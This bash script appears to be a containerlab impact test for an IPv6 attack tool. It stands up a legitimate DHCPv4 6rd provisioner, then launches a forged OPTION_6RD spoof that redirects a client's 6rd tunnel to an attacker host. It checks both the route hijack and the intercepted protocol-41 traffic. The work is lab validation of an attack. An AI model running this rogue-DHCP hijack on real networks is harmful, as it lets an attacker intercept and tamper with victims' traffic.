#!/usr/bin/env bash
# ptjanus6 6rd PROVISIONING-PLANE impact test (RFC 5969 DHCPv4 OPTION_6RD hijack).
#
# Stands up a legit DHCPv4 + OPTION_6RD server on `provisioner` and a 6rd CE client on
# `ce6rd`, proves the baseline 6rd softwire works end-to-end (ce6rd -> real BR -> victim6),
# then launches `tunnels-6rd-provision-spoof` on `attacker` alongside the legit server and
# asserts both [lab-instrumented] route/BR re-homing and [attacker-observable] encapsulated
# protocol-41 traffic arriving AT the attacker.
#
# Usage (after `sudo clab deploy -t tunnels.clab.yml`):  sudo bash impact_provision.sh
set -uo pipefail

LAB=ptjanus6-tunnels
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

REAL_BR=198.51.100.2
ATTACKER_V4=198.51.100.66
CE_V4=198.51.100.50
VICTIM6=2001:db8:7e::100

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }
cap_start(){ local n=$1 bpf=$2 out=$3 secs=$4
             onsh "$n" "rm -f $out"; onbg "$n" sh -c "timeout $secs tcpdump -lnU -i eth1 '$bpf' > $out 2>&1"; }
ce_gw(){ on ce6rd ip -6 route show default dev sitce0 2>/dev/null | grep -oE 'via ::[0-9.]+' | awk '{print $2}' | sed 's/^:://'; }

echo "== facts =="
echo "  legit provisioner 198.51.100.53 serves opt212 -> real 6rd BR ${REAL_BR}"
echo "  rogue server (attacker ${ATTACKER_V4}) forges opt212 -> rogue BR ${ATTACKER_V4}"
echo "  ce6rd leased IPv4 ${CE_V4} ; inner IPv6 target victim6 ${VICTIM6}"

onsh provisioner "pkill -f legit_prov_6rd.py 2>/dev/null; true"
onsh ce6rd "ip tunnel del sitce0 2>/dev/null; ip addr del ${CE_V4}/24 dev eth1 2>/dev/null; true"
# clab installs a management-net IPv6 default route on eth0 before exec, so victim6's
# `ip -6 route add default` in the yml fails with File exists; add the specific 6rd return route.
on victim6 ip -6 route replace 2001:6d::/32 via 2001:db8:7e::1 dev eth1

# ---------------------------------------------------------------- 0. BASELINE (legit only)
echo "== baseline: only the legit 6rd DHCPv4 provisioner is up =="
onbg provisioner python3 /opt/lab/legit_prov_6rd.py -i eth1 --br "$REAL_BR" --delay 0.0 --timeout 20
sleep 1
BASE_OUT=$(on ce6rd python3 /opt/lab/ce6rd_provision.py -i eth1 --dev sitce0 --window 5 2>&1)
echo "$BASE_OUT" | sed 's/^/    /'
BASE_GW=$(ce_gw)
echo "  [lab-instrumented] ce6rd default route via sitce0: ${BASE_GW:-<none>}"
if [ "$BASE_GW" = "$REAL_BR" ]; then
  ok "[lab-instrumented] BASELINE: ce6rd learned OPTION_6RD and routed IPv6 via real BR ${REAL_BR}"
else
  no "BASELINE: ce6rd default gw is '${BASE_GW:-<none>}', expected ${REAL_BR}"
fi

cap_start victim6 "icmp6 and ip6[40]==128" /tmp/6rd_base.cap 6
sleep 1
BASE_PING=$(on ce6rd ping6 -c2 -W2 "$VICTIM6" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
sleep 1
BASE_VIC=$(onsh victim6 "grep -c 'echo request' /tmp/6rd_base.cap 2>/dev/null | head -1")
echo "  ce6rd->victim6 ping received=${BASE_PING:-0}/2 ; victim6 saw ${BASE_VIC:-0} echo-req(s)"
if [ "${BASE_PING:-0}" -ge 1 ] && [ "${BASE_VIC:-0}" -ge 1 ]; then
  ok "[lab-instrumented] BASELINE datapath: 6rd softwire -> real BR -> victim6 round-trips"
else
  no "BASELINE datapath failed (ping=${BASE_PING:-0}, victim6=${BASE_VIC:-0})"
fi

# ---------------------------------------------------------------- 1. ATTACK (rogue OPTION_6RD)
echo "== attack: tunnels-6rd-provision-spoof (forged OPTION_6RD BR=${ATTACKER_V4}) =="
onsh provisioner "pkill -f legit_prov_6rd.py 2>/dev/null; true"
onsh ce6rd "ip tunnel del sitce0 2>/dev/null; ip addr del ${CE_V4}/24 dev eth1 2>/dev/null; true"
# clab installs a management-net IPv6 default route on eth0 before exec, so victim6's
# `ip -6 route add default` in the yml fails with File exists; add the specific 6rd return route.
on victim6 ip -6 route replace 2001:6d::/32 via 2001:db8:7e::1 dev eth1
onbg provisioner python3 /opt/lab/legit_prov_6rd.py -i eth1 --br "$REAL_BR" --delay 0.5 --timeout 25
onbg attacker $PT tunnels 6rd-provision-spoof --attack --i-am-authorized --target 198.51.100.0/24 \
     -i eth1 --server-ip "$ATTACKER_V4" --offer "$CE_V4" --router "$ATTACKER_V4" \
     --sixrd-br "$ATTACKER_V4" --sixrd-prefix 2001:6d:: --sixrd-prefixlen 32 --ipv4-masklen 0 \
     -c 0 --timeout 25
sleep 1

ATK_OUT=$(on ce6rd python3 /opt/lab/ce6rd_provision.py -i eth1 --dev sitce0 --window 5 2>&1)
echo "$ATK_OUT" | sed 's/^/    /'
ATK_GW=$(ce_gw)
echo "  [lab-instrumented] ce6rd default route after rogue DHCPv4 OFFER/ACK: ${ATK_GW:-<none>}"
if [ "$ATK_GW" = "$ATTACKER_V4" ]; then
  ok "[lab-instrumented] ATTACK: forged OPTION_6RD won; ce6rd re-homed 6rd default gateway to attacker ${ATTACKER_V4}"
else
  no "ATTACK: ce6rd default gw is '${ATK_GW:-<none>}', expected ${ATTACKER_V4}"
fi

cap_start attacker "ip proto 41 and src ${CE_V4} and dst ${ATTACKER_V4}" /tmp/6rd_atk.cap 7
sleep 1
on ce6rd ping6 -c2 -W1 "$VICTIM6" >/dev/null 2>&1 || true
sleep 2
ATK_ENCAP=$(onsh attacker "grep -c '${CE_V4} > ${ATTACKER_V4}' /tmp/6rd_atk.cap 2>/dev/null | head -1")
echo "  [attacker-observable] proto-41 packets captured AT attacker (${CE_V4} -> ${ATTACKER_V4}): ${ATK_ENCAP:-0}"
onsh attacker "grep '${CE_V4} > ${ATTACKER_V4}' /tmp/6rd_atk.cap 2>/dev/null | head -1 | sed 's/^/    atk: /'"
if [ "${ATK_ENCAP:-0}" -ge 1 ]; then
  ok "[attacker-observable] ATTACK datapath: ce6rd's encapsulated IPv6 egress now arrives AT attacker (6rd MITM, survey 7)"
else
  no "no encapsulated proto-41 traffic captured at the attacker"
fi

onsh provisioner "pkill -f legit_prov_6rd.py 2>/dev/null; true"

echo ""
echo "============ 6RD PROVISIONING IMPACT: ${PASS} passed, ${FAIL} failed ============"
exit $(( FAIL > 0 ? 1 : 0 ))
